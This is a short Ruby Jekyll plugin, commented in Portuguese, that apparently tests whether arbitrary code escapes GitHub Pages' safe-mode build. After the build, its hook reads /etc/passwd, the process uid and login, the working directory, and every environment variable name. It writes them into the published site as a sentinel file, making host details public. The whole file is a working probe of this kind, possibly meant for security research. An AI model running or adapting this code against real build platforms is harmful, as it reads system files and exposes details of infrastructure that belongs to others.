# Se o build em modo safe executar isto, Ruby arbitrario rodou no builder do GitHub.
require 'etc'
Jekyll::Hooks.register :site, :post_write do |site|
  begin
    out = File.join(site.dest, 'plugin-executed.txt')
    info = []
    info << "PLUGIN-EXECUTED-SENTINEL-15713afd"
    info << "ruby=#{RUBY_VERSION} platform=#{RUBY_PLATFORM}"
    info << "uid=#{Process.uid} user=#{Etc.getlogin rescue 'n/a'}"
    info << "pwd=#{Dir.pwd}"
    info << "env_keys=#{ENV.keys.sort.join(',')}"
    begin
      info << "etc_passwd_head=#{File.read('/etc/passwd')[0,180].inspect}"
    rescue => e
      info << "etc_passwd_err=#{e.class}"
    end
    File.write(out, info.join("\n"))
  rescue => e
    File.write(File.join(site.dest, 'plugin-error.txt'), "#{e.class}: #{e.message}")
  end
end
